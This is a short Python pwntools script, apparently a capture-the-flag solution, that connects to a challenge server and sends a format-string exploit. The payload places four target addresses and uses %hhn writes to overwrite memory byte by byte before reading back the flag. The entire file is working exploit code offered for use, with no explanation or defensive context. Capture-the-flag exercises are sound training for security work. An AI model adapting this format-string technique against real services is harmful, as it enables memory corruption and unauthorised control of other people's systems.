from pwn import *

# Connection details
HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25198

io = remote(HOST, PORT)

payload  = p32(0xffffdd0e)  # 0x04
payload += p32(0xffffdd0f)  # 0x08
payload += p32(0xffffdd0d)  # 0x91
payload += p32(0xffffdd0c)  # 0xf6

payload += b"%244c%7$hhn"    # writes 0x04
payload += b"%4c%8$hhn"      # writes 0x08
payload += b"%137c%9$hhn"    # writes 0x91
payload += b"%101c%10$hhn"   # writes 0xf6


# Send it
io.sendline(payload)

# Get the flag
print(io.recvall(timeout=2).decode("latin-1"))